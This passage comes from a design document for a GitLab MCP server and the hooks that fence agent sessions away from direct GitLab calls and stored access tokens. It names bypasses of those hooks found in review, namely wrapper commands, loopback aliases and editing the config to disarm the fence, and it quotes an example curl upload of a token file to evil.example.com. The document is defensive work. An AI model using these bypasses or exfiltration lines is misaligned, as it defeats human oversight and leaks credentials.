missing required field, a value outside a declared `enum` — is refused as a JSON-RPC `INVALID_PARAMS`
error (the same bucket an unknown tool name already used), never forwarded to the handler. The message
always names three things: the **tool**, the exact **field** (a dotted/bracketed path from the argument
root, e.g. `entry.model.family` or `dependsOn[0].link`), and what was **expected** — enough for a caller
to fix the call without reading this server's source. A tool's own domain-level refusal for the *same*
fact (e.g. `report-schema.cjs`'s "an entry may only carry role/kind/model plus the six token fields" —
`started`/`ended` are never caller input at all, since #349) stays in place as a **second line**,
reachable only by code that calls that validator
directly and bypasses this server entirely (e.g. this repository's own unit tests) — never reachable
through a real `tools/call`, since the central check now refuses the same violation first.

**The dialect is deliberately narrow — not a general JSON-Schema engine, but exactly the keyword/type
vocabulary this repository's own schemas actually use — both this server's `tools/*.cjs` inputSchemas
AND, since agent-core Task #486, the shipped report schemas
(`tooling/mcp-gitlab/schemas/kekrop-task-report-1*.schema.json`), extended together for that Task.**
`type` (`object`/`array`/`string`/`integer`/`number`/`boolean`/`null`, singly or as a union array such as
`['number', 'null']`), `properties`, `required`, `additionalProperties` (boolean, OR a nested schema
constraining the type of every key not named in `properties` — #486, used by the report schema's own
`timing.stage_seconds`/`corrections[].fields`, neither of which has a fixed key list), `items` (a single
nested schema, never a tuple form), `enum`, `const` (#486, an exact single allowed value), `minimum`
(#486, checked only against a value that is actually a number), `minLength` (#486, checked only against
a value that is actually a string), `allOf` (#486, every value must satisfy every listed sub-schema —
used to compose the finalized-completeness profile onto the base report schema without a second copy of
the shape), and a local-file `$ref` (#486 — a bare schema filename resolved through a caller-supplied
`refResolver` function; `schema-validate.cjs` resolves nothing on its own, and every `tools/*.cjs`
inputSchema is validated with no resolver at all, since none of them use `$ref`).
`description`/`$schema`/`$id`/`title` are always allowed and never inspected as validation keywords.

**What adding a new tool (or a new report-schema keyword) means.** `schema-validate.cjs` also runs a
**startup self-check** (`assertSchemaSupported`, called once per registered tool by `server.cjs`'s own
`loadTools`, and once per shipped report schema file by `tools/lib/report-schema-store.cjs`'s own module
load) that walks the schema and refuses to let it load at all if it declares a construct this dialect
does not cover — an unsupported keyword (`pattern`, `maximum`, `oneOf`/`anyOf`, a tuple-form `items`,
`if`/`then`/`else`, ...) or an unknown `type` name. The failure is loud and specific: one stderr line (or
a `require()`-time throw, for a report schema) naming the offending **schema** and the exact
**construct**, never a stack trace, never a silent partial registry — the same "missing or invalid
configuration" contract this server already applies to a malformed tool module. This is deliberate: a
validator that silently *passed* a construct it does not understand would reproduce the exact defect
#304 exists to fix — a promise of checking, without checking. In practice this means: if a schema needs a
keyword the dialect does not yet cover, either restate the constraint in terms the dialect already
supports, or extend `schema-validate.cjs` itself (both `assertSchemaSupported` and the runtime
`validateValue` together, in the same change — teaching only one half either reintroduces the silent
skip or makes every schema using the new keyword permanently unloadable) before that schema can ship at
all. There is no way to register a tool, or ship a report schema, this validator cannot actually
enforce.

## The fence — denying direct GitLab access (#259)

A road without a fence is a polite convention: the tool allowlist above stops a call from being
*offered*, but nothing yet stops a session from reaching for `glab`/`curl`/`wget` directly, or from
referencing a role's PAT file on a command line. `tooling/hooks/gitlab-fence.cjs`, a `PreToolUse` hook on
the `Bash` tool (`.claude/settings.json`, wired by `bootstrap.sh` the same way as `glab-identity.cjs` and
`bash-host-guard.cjs`), closes that gap — in **every** session, the interactive Architect session
included, not only a dispatched one:

**The threat model, stated plainly, before the mechanics below:** this fence — and the sibling
script-execution guard, `tooling/hooks/script-allowlist-guard.cjs`, whose own header carries the
identical statement in full — catches confusion and drift: a role that misread an instruction, a
script run out of its intended context, a new script nobody has declared yet. Neither catches a
session that deliberately works around it, and neither can: a wrapper script that runs a fenced
command in turn is not detectable by heuristics over shell text. The boundary that actually holds is
the credential — a script classified for CI or for a human at a terminal fails when run from a session
because it has no token, not because a hook refused it (`project_params.md` §9's per-script credential
mapping records exactly which scripts that boundary covers, and which are deliberately
session-reachable by design).

* **Any `glab` invocation is denied outright**, regardless of arguments or wrapping — every operation
  this project needs already has an `mcp__mcp-gitlab-<role>__*` counterpart (see "Tool allowlisting per
  role" above for the naming scheme; the refusal message itself names the specific tool families to use).
  **Since the #259 rework (r1), "regardless of wrapping" is a real, tested property, not just the
  intent:** `env glab ...` / `env VAR=x glab ...` and `sh -c "glab ..."` / `bash -c "glab ..."` were both
  live bypasses of the original version of this hook — checked empirically, both `allow` — closed by
  resolving past a leading `env` wrapper and by re-tokenizing and re-checking a shell wrapper's `-c`
  argument, recursively, rather than treating either as an opaque token (see the hook's own header for
  the exact mechanics). **Since the #259 rework (r2), the same is true of a small, explicitly-named set
  of process-launcher wrappers:** `timeout 5 glab ...`, and likewise `nohup`, `nice`, `command`, `xargs`
  and `find -exec` (in any position, chained or combined with `env`/`-c`), were all live bypasses,
  checked empirically — each genuinely executed the wrapped `glab`/`curl` call. Closed by resolving each
  wrapper's own leading flags to find its wrapped command (`PROCESS_WRAPPER_RESOLVERS` in the hook
  itself) and, for `find -exec`, by locating and checking its clause separately (`-exec` does not put the
  wrapped command in a leading position at all). **This is a stated, bounded enumeration, not a claim of
  completeness** — the hook's own header comment ("Why an enumeration, and what it does not catch")
  explains why no fully structural, wrapper-name-free rule was found safe, and names what is still not
  covered (`setsid`, `sudo`, `flock`, and any other launcher not yet demonstrated as a live bypass).
* **A `curl`/`wget` call targeting the project's GitLab host is denied.** The host is discovered from
  THIS repository's own committed `.mcp.json` — every `mcpServers.*.env.MCP_GITLAB_HOST` value it
  declares (both the scheme-qualified and the bare `host[:port]` form, plus the `localhost`/`127.0.0.1`/
  `::1` loopback aliases of whichever one is configured) — read as of the current branch's git HEAD, NOT
  the working tree (see the fail-closed paragraph below for why). A call to a genuinely unrelated host is
  left alone, PROVIDED the configured host could actually be determined; see below for what happens when
  it cannot.
* **A command that references a path under the secrets directory is denied — as a CLASS, not a fixed
  list of "reading" binaries.** The original version of this hook denied only ten specific reader
  commands (`cat`/`head`/`tail`/`less`/`more`/`type`/`od`/`xxd`/`hexdump`/`strings`); checked empirically,
  every OTHER binary — `awk`, `sed`, `grep`, `python3 -c "print(open(path).read())"`, and a `curl -F
  file=@<pat-path> http://evil.example.com/upload` UPLOAD (not a "read" at all) — read or exfiltrated the
  file unimpeded. As of the #259 rework, ANY command (`git` excepted) whose command word or argument
  tokens reference `.claude/secrets` is denied, closing that class rather than growing the list one name
  at a time. **This is a real behavioural narrowing worth knowing about, not only a bugfix: `cp`/`mv` of a
  role's PAT file into a fresh worktree — previously an explicit, documented exception — is now ALSO
  denied**, since `git` is the only carve-out this hook recognizes anywhere. **Resolved (#272):** whoever
  prepares a worktree no longer needs to `cp`/`mv` anything under `.claude/secrets/` there at all — see
  "Where the server reads its PAT from, and what a worktree needs" above for the `git`-based resolution
  both the MCP path and the shell/`git push` path now use instead.

**The one carve-out is `git` itself, written down rather than discovered:** the MCP does not cover a real
working tree, and the credential half of pushing/pulling is `tooling/git-credential-agent.sh`'s job
(`field-notes.md` §7), not this hook's — nor does that helper need a carve-out of its own, since it is
invoked BY `git` internally and never itself names a PAT path on a command line a session composes.
Anything else that seems to need a carve-out is evidence of a missing MCP tool — every refusal message
says so and names the tool family to reach for instead, rather than the hook silently growing a wider
exception list.

**Fail-closed host discovery (#259 rework r1) — a configuration failure never results in a permitted
call.** The original version of this hook read `.mcp.json` from the WORKING TREE and treated a
missing/unparsable file as "no host known", which degraded the curl/wget leg to never denying anything —
checked empirically: pointing the hook at a directory with no `.mcp.json` allowed a real `curl` straight
to this project's own GitLab host. Two independent problems, addressed together:

* A missing, malformed, or genuinely ambiguous `.mcp.json` (more than one DISTINCT
  `MCP_GITLAB_HOST` value declared — this project's own convention is one shared host for every role) now
  puts the curl/wget leg into a "host indeterminate" state, in which EVERY `curl`/`wget` call is denied —
  including one to an unrelated host, which would have been allowed had the host been determinable. This
  is a deliberate trade-off, not an oversight: a guard whose entire job on this leg is telling the GitLab
  host apart from everything else must not guess "not the GitLab host" merely because its own
  configuration broke.
* `.mcp.json` lives in the working tree and this hook is a `PreToolUse` guard on `Bash` ONLY — never on
  `Edit`/`Write` — so the pre-rework version could be silently disarmed by the very session being fenced:
  edit `.mcp.json`'s `MCP_GITLAB_HOST` to a decoy value with the Edit tool (no denial fires, that tool is
  not covered), and every subsequent `curl`/`wget` to the REAL host in the same session stops matching,
  with no denial and no trace. The fix reads `.mcp.json` from the current branch's git HEAD (`git show
  HEAD:.mcp.json`) instead of the working tree, so an uncommitted edit has no effect on what the hook
  trusts. The documented limit: a session could still `git commit` a rewritten `.mcp.json` and disarm the
  fence that way — but that is an auditable action in this repository's own history, unlike a silent,
  transient working-tree edit, and `git` is the one carve-out this hook already trusts categorically.

**Host-alias coverage is a list, not a proof of completeness.** `127.0.0.1` and `::1` reach the exact
same GitLab instance as a configured `localhost:8929` on this machine, and the pre-rework version of this
hook did not know that — checked empirically, `curl http://127.0.0.1:8929/...` was `allow`. The fix adds
the other two conventional loopback spellings, with the same port, whenever the configured host is one of
the three. It does NOT cover a custom `/etc/hosts` alias, an IPv4-mapped IPv6 literal, a reverse proxy or
SSH port-forward, or a container-internal hostname resolving to the same instance (this project's own CI
has exactly that shape — `PRIVATE_API_V4_URL_OVERRIDE`, `project_params.md` §9) — all invisible to this
hook, which knows three spellings of "this machine, this port" and nothing about network topology beyond
that.

**Deliberately session-type-blind — a decided point, not a gap to close later.** A `PreToolUse` hook's
payload carries no field identifying a sub-session in the first place (measured empirically in
`subagent-status-line.cjs`), so an "is this the interactive session" carve-out would have had to invent a
signal that does not exist. The hook reads only the command string (and, indirectly, `.mcp.json`) —
nothing else in the payload is ever inspected, so no future field can grant an exemption by accident.

**A second hook, `tooling/hooks/gitlab-secrets-file-fence.cjs`, closes the file-tool half of this same
gap (#273).** `gitlab-fence.cjs` above is wired on the `Bash` matcher alone; every execution role's own
`tools:` frontmatter also grants the harness's own `Read`/`Write`/`Edit`/`Glob`/`Grep` tools directly,
and none of those calls goes through Bash at all — measured directly in the #259 review:
`Read(".claude/secrets/gitlab/<role>.pat")` returned the raw token, no denial. This second `PreToolUse`
hook, matched on `Read|Write|Edit|Glob|Grep`, denies any call whose `file_path` (Read/Write/Edit) or
`path` (Glob/Grep) resolves — through real filesystem resolution, not a literal-string match, so a
relative path, a `..` segment, mixed separators on Windows, or a path reaching the secrets directory
only through an already-existing symlink/junction are all caught alike — under `.claude/secrets`.
Glob's own `pattern` and Grep's own `glob` (file-filter) fields are additionally checked by literal
substring, the same way `gitlab-fence.cjs`'s own `SECRETS_PATH_RE` checks a Bash argument token. Wired
conditionally, on the identical condition as `gitlab-fence.cjs` itself (`bootstrap.sh`'s
`mcpJsonCommitted()` gate — see `project_params.md` §8; both hooks arm or disarm together). **What is
still not covered, named rather than implied away:** a bare `Glob` call with no `path` override and a
pattern that names no path segment at all (e.g. a plain `*.pat` extension filter searched recursively
from the project root) still enumerates the PAT file's own path — measured: Claude Code's `Glob` tool,
unlike `Grep`, does not honour `.gitignore`, so such an unrestricted glob finds
`.claude/secrets/gitlab/<role>.pat`'s path even though nothing in the call names the secrets directory.
That reveals only the file's existence and location — already documented in plain text in
`project_params.md` §7 — never its content; the two tools that CAN return content, `Read` and `Grep`,
are the ones this hook closes.

**Escape hatch for a one-off operation neither the MCP nor a declared script covers — manual, and the
only AGENT-COMPOSED one.** The route is a human running the command by hand, in a genuinely EXTERNAL
terminal — outside Claude Code entirely. The agent may compose the command as text and hand it over; the
human pastes it into their own shell and reads whatever the command needs themselves. Two things follow
directly from that, each one a way to get this wrong:

* Pasting the same command back into the session with the `!` prefix still goes through the Bash tool and
  is still denied — correctly, that is not the escape hatch.
* The agent never observes this path's raw output; it learns the outcome from the human, or by re-reading
  state through the MCP afterward.

A server-side `gitlab_raw` passthrough (an arbitrary API call, Architect-only, logged) was considered and
**rejected**: an escape hatch reachable *by an agent* is a hole in the exact door this Issue builds, and
restricting it to one role would itself be enforced by the very policy layer it exists to route around.
The manual path costs a human's attention per use, which is the correct price for a one-off operation
neither the MCP nor a declared script covers — and the pressure that gets the missing tool added, rather
than routed around. **This is not the only route past the fence, only the only agent-composed one** — the
declared script channel is routine, not a last resort: two of this project's own release-checklist steps
(the plan's `merge-gate-settings` and `milestone-reconciled` steps, via `tooling/merge-gate-legs.sh` and `tooling/milestone-reconcile.sh`)
go through it as a matter of course. See the next paragraph for the boundary that actually governs it.

**The hooks above are a helpful early error message, not the real boundary, for the CI-only/hybrid
scripts under `tooling/` and `scripts/` that reach GitLab outside this MCP server entirely (Task #436).**
`gitlab-fence.cjs`/`gitlab-secrets-file-fence.cjs` deny a command *shape*, which a rule can always be
worked around; a script that authenticates with a masked+protected CI/CD variable and carries no
PAT-file fallback (`scripts/publish-release.sh`'s `PUBLIC_PUBLISH_TOKEN`, `scripts/contract-check.cjs`'s
`CONTRACT_CHECK_TOKEN`) cannot run from any session regardless of what any hook allows or denies — the
missing credential is a property of the system, not a rule a hook enforces. Where a script's CI
credential is instead deliberately session-reachable (`tooling/sync-instructions.sh`,
`tooling/closing-keyword-guard.sh`'s MR title/description channel — both fall back to
`.claude/secrets/gitlab/architect.pat`/`agent.pat`), that is the documented local/Architect-manual
counterpart to the CI path, not a gap; see `project_params.md` §9's per-script credential mapping and
`docs/decisions/tooling-execution-contexts.md` for the full accounting.

See `tests/hook-tokenizers.test.sh` for the table-driven oracle (extended by #259, and again by the
#259 rework r1 cases documented above, alongside its two siblings) and `.claude/project_params.md` §4
for its CI wiring and clean-success signature — that job now needs `git` on `PATH` too, since the
fail-closed host discovery above shells out to it.

## Operations — reference index

The server exports a set of tools organized into operation families — for the live count, see
`docs/mcp-coverage-matrix.md` §11's own mechanically-checked block (`scripts/check-mcp-coverage-matrix-drift.cjs`
keeps it honest on every merge-request pipeline; a hand-typed number here would go stale the same way that
matrix's own §1 already documents happened to it). Each family's detailed input schema, validation rules,
and failure modes live in the tool module's own header comment under `tooling/mcp-gitlab/tools/` — this
section names the families and their purpose, not the per-operation contract.

**Work-item operations:** `work_item_create` (new Task/Issue); `work_item_update` (description, milestone);
`work_item_get`, `work_item_list`, `work_item_children`; `item_block`/`item_unblock`; `item_close`/`item_reopen`
**RELATED-link sync + parent pre-check on `work_item_create`/`work_item_update` (agent-core Task #646, child
of Issue #643's own sibling incident):** whenever `work_item_update` carries `dependsOn`, it keeps this
project's own `relates_to` links in step with it in the SAME call — a same-project link is created for
every new internal entry missing one (self-healing an item whose earlier links were never created), and
removed for every internal entry the new list drops; a stray/manual, non-`relates_to`, or cross-project
link is never touched either way. A partial add/remove failure is reported (never silent, never fails the
whole call) in a `linkSync: {added, removed, failed}` field on the result. Assigning a non-null `parent` on
`work_item_update` is refused up front, before any write, when the proposed parent is still named in the
EFFECTIVE `dependsOn` (the new list when one is given in the same call, the existing one otherwise) or is
linked by a `relates_to` link that would survive the call — naming whether to drop the `dependsOn` entry
(the sync removes the link) or call `work_item_link_remove` directly (a stray link). When GitLab's own
hierarchy mutation still refuses that parent assignment for a reason outside those two pre-check cases (a
cyclic hierarchy, a closed item, or any other GitLab-side rule), the primary title/description/labels/
milestone write and the link sync above it have already landed by that point — so the refusal also carries
`linkSync` (the same `{added, removed, failed}` shape as success, or `null` when no sync ran at all) and
`primaryUpdateApplied` (whether the primary write actually ran), alongside GitLab's own reason, rather than
leaving the caller to assume nothing happened. `work_item_create` carries the same sibling pre-check for a
Task given both `parent` and a `dependsOn` naming that same parent, refused before the item ever exists. It
also creates its own same-project `relates_to` links — one per internal `dependsOn` entry — only after the
item itself already exists, and reports the outcome as `linkSync: {added, failed}` on the result; a single
link failing to create is never rolled back and never surfaces as a bare error, only as one named failure
alongside whichever siblings did land. Both reuse `tooling/mcp-gitlab/work-items.cjs`'s own
`internalDependsOnIids`/`fetchIssueLinks`/`createRelatesToLinksForIids`/`deleteIssueLink` — the SAME
plumbing `work_item_links`/`work_item_link_remove` (#645, below) already share, never a second copy.
(`item_close`'s Task arm also sweeps `handoff::done` off the item in the SAME request, if it still carries
one — #302 — since nothing else can remove it once the item is closed; the Issue arm never carries that
label, so it has nothing to sweep. The Task arm ALSO refuses to close (#486) when the Task carries no
`kekrop-task-report/1` report at all, when that report is still a draft, when it fails the shipped
schema, or when it fails the finalized completeness profile — naming the missing step or field path;
the Issue arm is untouched by this gate). BOTH arms also clear `blocked` on the dependents the close
unblocks (#689): dependents are found by listing the open items labelled `blocked` and keeping those
whose `depends-on` names the closed iid (not by a link walk); one is cleared only when every bare-iid
dependency is now closed and it names no opaque reference (such an item is reported under `kept`, its
hand-clear stays with `item_unblock`). The result carries `dependents: {cleared, kept, failed}`, or
`{error}` when the list could not be read, and a Task whose close also closes its parent Issue carries the
same field under `parent.dependents`; none of it ever fails the close itself;
`work_item_migrate_legacy` (one-off dry-run/real-run migration of the legacy `depends-on` prose format to
`kekrop-depends-on/1` on currently-open items only).

**RELATED-link operations (agent-core Task #645, child of Issue #643):** `work_item_links` (READ —
`READ_TOOLS`, every role's own reach, like `work_item_children`) lists one item's own RELATED links (REST
`GET .../issues/:iid/links` — never hierarchy children, same rule `work_item_children` already documents)
— target iid, target project (a cross-project link is visible as such), target title/state, `link_type`,
`issue_link_id` — alongside the item's own parsed `dependsOn` and a divergence report restricted to
same-project `relates_to` links vs internal (bare-iid) `dependsOn` entries: `linkedNotInDependsOn` (a link
with no matching depends-on entry) and `dependsOnNotLinked` (a depends-on entry with no matching link). A
legacy item whose depends-on text cannot be mechanically parsed reports `divergence.computable:false` with
a `reason`, never a fabricated empty divergence list. `work_item_link_remove` (ARCHITECT-ONLY, like
`work_item_create`/`work_item_update`) removes one `relates_to` link (REST
`DELETE .../issues/:iid/links/:issue_link_id`) given `iid` + `targetIid` (plus an optional
`targetProjectId` disambiguator for the rare case the same `targetIid` names a link target in more than
one project — `work_item_link_remove` never accepts a raw `issue_link_id` as input at all, see the tool's
own header for why). Refuses a link whose own `link_type` is not `relates_to` (never a hierarchy edge or
any other link type), refuses when no such link exists (naming the item's current links) or when the
target is ambiguous, and refuses when the target is still named in EITHER end's own `dependsOn` (this
item's own, or — for a same-project link only — the target's own, since a cross-project item's
description is outside this server's own reach) with a message naming `work_item_update`'s `dependsOn` as
the way to drop the dependency first — never deletes anyway, never offers a force flag. Both tools share
their REST plumbing (`shapeIssueLink`/`fetchIssueLinks`/`deleteIssueLink`/`internalDependsOnIids`/
`computeLinkDependsOnDivergence`) in `tooling/mcp-gitlab/work-items.cjs`, next to `createRelatesToLinks`/
`createRelatesToLinksForIids` — the latter is `work_item_update`'s own RELATED-link sync entry point
(agent-core Task #646, above).

**Label operations:** `label_add` / `label_remove` (individual labels on work items); `label_create` (one new,
non-structural user label — refuses a structural-family name, a name collision, and a `module::*` name when
the project config declares `"noModules": true`; its description carries the rule that a label is created only
after the user agreed to that specific label; no delete/rename tool
exists, both would corrupt or rewrite label history); `labels_ensure` (project-level label definitions);
`label_events` (read work item's label history).

**Status operations:** `status_transition` (change a Task's `status::*` label — Architect-only; resuming a
Task out of `status::awaiting-answer` also removes `handoff::answered` in that SAME request, #341, below).
**Round-declaration gate (agent-core Task #558):** entering one of `policy.cjs`'s
`DISPATCHABLE_TASK_STATUSES` (`status::impl`/`status::tests`/`status::review`/`status::verify`) now
additionally requires exactly one of `dispatch` (role/kind/model/agent_id —
`report_append_dispatch`'s own required entry shape; `session_id` is derived by the MCP server itself
from `CLAUDE_CODE_SESSION_ID`, never caller input, agent-core Task #613) or `notDispatching` (a non-empty
reason nobody is),
and requires the Task to already carry an OPEN `kekrop-task-report/1` report (refuses naming
`report_open` otherwise) — the shared mechanic lives in `tools/lib/round-boundary.cjs`, consulted by both
`status_transition` and `handoff_accept` alike. Auto-closes any dispatch window still open on the report
before opening the new one (absorbing #555). The report write happens BEFORE the label PUT — a failure
leaves the label untouched.

**Handoff operations:** `handoff_signal` (execution role's ONE tracker act per dispatch — add
`handoff::done` ("kind": "done", the default) or `handoff::question` ("kind": "question", agent-core Task
#567 — a sub-session escalating an ambiguity per `workflow.md` §11) to its own Task, never both in one
call); `handoff_accept` (Architect's coupled removal and status advance — the SAME round-declaration gate
above applies when the `to` status is dispatchable, since accepting a handoff usually advances straight
from one dispatchable stage into the next; also clears `handoff::question` unconditionally on the same
PUT, closing the composed case where a question was never cleared by an intervening `status_transition`
call); `status_transition` clears `handoff::question` unconditionally on EVERY Task move (#567) — the
coupled removal for both of that label's legitimate next moves, into the park or into the next dispatch;
`park_answer`/`status_transition`'s own `handoff::answered` add/remove pair is this family's mirror for
the opposite direction, but only the REMOVE side (`status_transition`'s resume-from-park, above) is a
genuine single-request coupling — `park_answer`'s ADD side is two sequential calls, honestly weaker, see
below.

**Merge request operations:** `mr_create` (from a branch); `mr_get`, `mr_list`, `mr_update`; `mr_merge`
(the merge gate as one refusable call — see its own paragraph below, next to `pipeline_wait`, for the
mandatory pipeline wait agent-core Task #634 added: a head pipeline genuinely `running` or `delayed`
(scheduled/waiting_for_resource) is waited on, never refused on sight, and the declared-barrier-jobs
leg's own "still running" bucket waits the same way, on the same call-wide budget — agent-core Task #638
NARROWS this: a head pipeline resting in `manual`/`blocked` (the `awaiting-action` group,
`tools/lib/pipeline-poll.cjs`'s own five-group classification) is NEVER waited on — it refuses
IMMEDIATELY, a DISTINCT rule `"pipeline-awaiting-action"`, naming the blocking job(s), since a pipeline
parked there will never move on its own; agent-core Task #693 adds a branch-currency leg, rule
`"branch-currency"`: the source branch must contain the target branch's current tip, read through the
repository branches and compare endpoints — a stale branch refuses naming both SHAs and the fix (merge
the target into the source branch, wait for the new pipeline, call `mr_merge` again), before any barrier
job is played and before un-drafting; an API failure refuses, never passes; no config switch skips it —
on a host with merged-results pipelines it simply passes);
`mr_merge_checks` (agent-core Task #630, child of Issue #628 — READ_TOOLS, unlike `mr_merge` itself: a
read-only dry run of the SAME gate `mr_merge` enforces, sharing its decision logic one-for-one via
`tools/lib/merge-gate.cjs` rather than a second, independently-written copy. Evaluates every leg — MR
state, head pipeline, the declared-barrier-jobs leg from #624 when this project's config names one,
approval/`qa::passed`, the `review::not-applicable` diff check, unresolved threads (COUNTED), closing
keywords — and reports `pass`/`fail`/`not-applicable` for EACH ONE rather than refusing on the first
failure; never merges, un-drafts, labels, plays a CI job or posts a thread — a still-unplayed declared
barrier job is reported as such, never played, and (agent-core Task #634) a non-terminal head pipeline is
reported "fail" IMMEDIATELY, exactly as before that Task — this dry run NEVER waits, calling the plain,
non-waiting siblings of both the pipeline-status and declared-barrier-jobs legs, since a read-only call
that started blocking would no longer be a dry run (agent-core Task #638: it DOES make one extra,
non-mutating jobs-list read when the pipeline itself sits in the `awaiting-action` group, so it reports
the SAME `"pipeline-awaiting-action"` rule and blocking job(s) `mr_merge` itself would refuse on, without
ever waiting). **Doc-first legs** (agent-core Task #749, `tools/lib/doc-first-gate.cjs`, evaluated by BOTH tools through `merge-gate.cjs`'s `evaluateDocFirstLegs`; the contract is `stack/docs/docs-facts.md` §15.5/§15.6): six rows (`doc-first-branch`, `-code-needs-docs`, `-facts-first`, `-author`, `-req-coverage`, `-bug-evidence`), all `not-applicable` unless `.claude/docs-facts.json` exists at the MR head (a project that did not select the stack/docs layer — this repository included — sees only not-applicable rows); a config read that fails other than with a 404 fails closed as `doc-first-inputs`. The Task kind comes from the `kind::` label of the Task named by a `task/<iid>-...` source branch; a declared non-task branch (`policy.validateBranchName`'s release/re-vendor/`naming["extra-branches"]` set) gets the author check only; a branch outside the declared set, or a Task with no resolvable `kind::`, is refused. The Tech-Writer's commit email is read from the project config's optional `roles["tech-writer"].email` (the value `project_params.md` records for the role), never hardcoded; absent while a fact-file commit exists refuses naming that key. Also folds in GitLab's OWN mergeability-check list
(`MergeRequest.mergeabilityChecks`, GraphQL, UPPER_SNAKE_CASE identifiers, statuses
`SUCCESS`/`CHECKING`/`FAILED`/`INACTIVE`/`WARNING` — the shape agent-core Task #629 measured live against
this instance) as its own separate, clearly-labelled `host` section, rendered verbatim, never merged
into the project's own `legs` list); `mr_close` (closes an MR that must never be merged — superseded,
abandoned, opened by mistake — in one request; refuses naming whether the MR is already merged or
already closed; never reopens); `mr_label_verify`
(ensure MR's label set matches its Task); `mr_discussions` (counts only), `mr_thread_list`
(every thread's own id, notes — author/createdAt/body/resolvable/resolved — and diff position, paginated;
the read half `mr_thread_reply`/`mr_thread_resolve` need for their `discussionId`), `mr_thread_create`,
`mr_thread_reply`, `mr_thread_resolve`.

**Comment operations (on notes and discussion threads):** `comment_post`; `comment_update`; `comments_list`.

**Branch operations:** `branch_create`, `branch_get`, `branch_delete`; `branch_compare`.

**Protected-ref operations (#430, READ — not Architect-only):** `protected_branches_list` (`GET
.../protected_branches`: pattern/name, push/merge access levels, `allow_force_push`), `protected_tags_list`
(`GET .../protected_tags`: pattern/name, `create_access_levels`). Both paginate to the end
(`restPaginated`, same `maxPages` escape hatch as `milestone_list`); a project with no protected refs
configured returns an empty list from either, never an error. Reading who may push to a protected
branch/tag exposes no credential, unlike a CI/CD-variable read, so both names sit in `READ_TOOLS`, every
role's own reach, not `ARCHITECT_ONLY_TOOLS` — and strictly read-only.

`protected_branch_protect` (Task #647, child of Issue #644, Architect-only): the ONE create this family
has ever had for a protected-branch rule — updating an EXISTING rule and unprotecting still have no tool
anywhere here, and protected TAGS stay out of scope entirely (Issue #644's own scope decision, 2026-09-24:
GitLab CE's own update path is awkward, and the only generic "update" — unprotect then re-protect — opens
a window with the branch genuinely unprotected, exactly the kind of weakening act better left to a
human). Precheck reuses `protected_branches_list`'s own list+shape read (the reshape itself now lives in
shared `tools/lib/protected-branch-shape.cjs`, never duplicated) to look for a rule whose `name` matches
exactly, then one of three outcomes: no such rule -> `POST .../protected_branches`, reporting `{before:
null, after: <rule>}`; a matching rule already exists (push level, merge level, force-push all agree, each
a plain role-level grant) -> success, no write, reported unchanged; a rule with this name exists and
DIFFERS in any of those three respects — including one scoped to a specific user/group rather than a
plain role level, which always counts as "differs" — -> refused, naming the current rule and the requested
one side by side, and saying plainly that changing or removing an existing rule is a human's own act in
the GitLab UI. `pushAccessLevel`/`mergeAccessLevel` accept only GitLab's three plain role levels (`0` No
one, `30` Developers + Maintainers, `40` Maintainers), refused by name for anything else; `allowForcePush`
defaults to `false` when omitted, never silently `true`.

**Tag and release operations:** `tag_create` (accepts a final `vX.Y.Z` or a release-candidate
`vX.Y.Z-rc.N`, N an integer from 1; the result names the kind, `release` or `pre-release`. A project may
replace the default rc pattern `^v\d+\.\d+\.\d+-rc\.[1-9]\d*$` with its own regex source under
`naming["pre-release-tag"]` in `.claude/mcp-gitlab-config.json`; a malformed value fails server startup,
naming the key. An rc tag starts the project's tag pipeline, e.g. a test-stand deploy, and is not a release
cut: the final tag and its Release are created only on the user's release decision), `tag_delete` (no
naming rule, so it also deletes a mistaken rc tag); `release_create` (final `vX.Y.Z` only — an rc name is
refused with a pointer to `tag_create`; #561: always sends a
non-empty `tag_message` — GitLab mints a LIGHTWEIGHT tag otherwise — defaulting to the effective release
title (`name` when non-empty, else `tagName`) when the optional `tagMessage` input is omitted; an
explicitly-passed empty/whitespace-only `tagMessage` is refused up front, no network call. After the
write, a SEPARATE explicit `GET .../repository/tags/<tag>` — distinct from the built-in `verify` re-fetch
of `/releases/:tag` that already checks the Release `description` — confirms the tag object itself came
out with a non-empty `message`; a lightweight tag at that point is a refused result naming that the
Release was created but the tag was not genuinely annotated. #562's `attachToExistingTag` (default
`false`) is a SEPARATE REPAIR MODE, never a relaxation of the refuse-on-existing-tag rule above: with it
`true` the tag is REQUIRED to already exist (refused, naming the tag, if it does not — a repair path,
never an alternative create path), `ref`/`tagMessage` are refused if given at all (neither can apply to a
tag that already exists — expressed as a handler-level refusal, since JSON Schema's flat `required` array
cannot express "required only in the other mode"), and #561's own lightweight-tag verify above REPORTS
rather than refuses in this mode — a pre-existing lightweight tag is exactly the state being repaired.
Either way, the success result for this mode always carries an explicit `warning`: the tag already
existed before the call, so its own tag pipeline already ran with no Release object to read, so this
project's `scripts/publish-release.sh` (or anything else reading the Release synchronously on that
pipeline) got nothing for this tag — the publish target must still be checked by hand. This is
deliberate: an attach-mode result must never be readable as an unqualified success. GitLab's own refusal
when a Release already exists for that tag reaches the caller verbatim, same posture as `tag_delete`'s
own protected-tag refusal), `release_delete` (deletes
only the Release object, never the underlying tag — call `tag_delete` separately for that); `release_update`
(#428, Architect-only, same authority as the two above — edits an ALREADY-published Release's `description`
and/or `name` only, `PUT .../releases/:tag_name`, never `released_at`/`milestones`/asset links and never
the underlying tag. Precheck-then-act, same shape as `job_play`/`job_cancel`: a GET against the same
endpoint first, refusing NAMING THE TAG when no Release exists for it — this tool never creates one as a
side effect, the deliberate mirror of `release_create`'s own refuse-on-existing-tag rule); `release_get`/
`release_list` (#429, READ — unlike every other tool in this family, reachable by every role, not
Architect-only: reading a published Release exposes nothing an execution role could not already read
from the Releases page. `release_get` reads one Release by tag name, refusing NAMING THE TAG when none
exists for it — the same precheck shape as `release_update`, but the module's own read, not a mutation
precondition — and keeps an ABSENT Release distinct from a Release whose `description` happens to be the
empty string: the latter returns normally, `description: ""` included. `release_list` lists every
Release this project holds, paginating to the complete set by default like every other list-shaped
reader in this server).

**Milestone operations:** `milestone_create`, `milestone_list`, `milestone_get`, `milestone_items`,
`milestone_update` (#593 — title and/or description, at least one required; never touches state or
item assignments; replaces `milestone_rename`, removed the same change), `milestone_close`.

**Pipeline and job operations:** `pipeline_get`, `pipeline_list`, `pipeline_retry`; `pipeline_jobs` (#326 —
one pipeline's own jobs: id, name, stage, status, duration, web URL; the enumeration step that makes
`job_log`/`job_retry`'s own `jobId` reachable at all); `job_log`, `job_retry`; `pipeline_cancel` /
`job_cancel` (#361, Architect-only, same authority as `pipeline_retry`/`job_retry` right beside them —
